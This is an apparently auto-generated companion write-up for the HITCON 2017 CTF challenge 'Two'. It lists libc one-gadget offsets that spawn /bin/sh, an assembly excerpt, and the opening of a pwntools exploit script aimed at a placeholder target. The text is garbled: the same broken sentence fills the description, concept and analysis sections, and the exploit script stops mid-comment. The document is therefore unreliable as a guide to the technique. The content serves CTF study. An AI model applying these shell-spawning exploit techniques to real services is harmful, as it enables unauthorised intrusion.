# Two

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F76EE1501715F4FB`
> Repository: yuawn/CTF
> Original path: 2017/HITCON_2017_quals/Two/README.md
> Source: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2017/HITCON_2017_quals/Two/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2017
**Difficulty:** 

## Description

23 solved Two gadgets. one After several trying... After calling malloc it cause r9 = 0 and rdx = 0 , Wonderful!!!!!!!

## Concept

23 solved Two gadgets. one After several trying... After calling malloc it cause r9 = 0 and rdx = 0 , Wonderful!!!!!!!

## Objective

Reproduce the documented solution for Two and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Misc 274

## Tools

python, pwntools

## Phases

### analysis: Misc 274

23 solved Two gadgets. one After several trying... After calling malloc it cause r9 = 0 and rdx = 0 , Wonderful!!!!!!!

```asm
ce0e9:	48 8d 3d 50 cb 0b 00 	    lea    rdi,[rip+0xbcb50]        # 18ac40 
ce0f0:	4c 89 ce             	    mov    rsi,r9
ce0f3:	e8 68 f6 ff ff       	    call   cd760
```

**Expected:** 0xce0e1 execve("/bin/sh", [rbp-0x78], [rbp-0x50])
constraints:
  [[rbp-0x78]] == NULL || [rbp-0x78] == NULL
  [[rbp-0x50]] == NULL || [rbp-0x50] == NULL
...
#!/usr/bin/env python
from pwn import *

# <REDACTED_FLAG>

context.arch = 'amd64'
l = ELF('./libc.so.6')

host , port = '{target_ip}' , 31337
y = remote( host , port )

'''
0x4557a execve("/bin/sh", rsp+0x30, environ)
constraints:
  [rsp+0x30] == NULL

0xcde41 execve("/bin/sh", r15, r13)
constraints:
  [r15] == NULL || r15 == NULL
  [r13] == NULL || r13 == NULL

0xce0e1 execve("/bin/sh", [rbp-0x78], [rbp-0x50])
constraints:
  [[rbp-0x78]] == NULL || [rbp-0x78] == NULL
  [[rbp-0x50]] == NULL || [rbp-0x50] == NULL

0xf1651 execve("/bin/sh", rsp+0x40, environ)
constraints:
  [rsp+0x40] == NULL

0xf24cb execve("/bin/sh", rsp+0x60, environ)
constraints:
  [rsp+0x60] == NULL
'''

'''
ce0e9:	48 8d 3d 50 cb 0b 00 	    lea    rdi,[rip+0xbcb50]        # 18ac40 
ce0f0:	4c 89 ce             	    mov    rsi,r9
ce0f3:	e8 68 f6 ff ff       		call   cd760 

constrains:
  r9  == 0
  rdx == 0

'''

# After calling `ma

## Source

- Repository: `yuawn/CTF`
- Path: `2017/HITCON_2017_quals/Two/README.md`
- Commit: `21b4244cdae98033b943bbee8c69674510fa7a99`
- URL: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2017/HITCON_2017_quals/Two/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
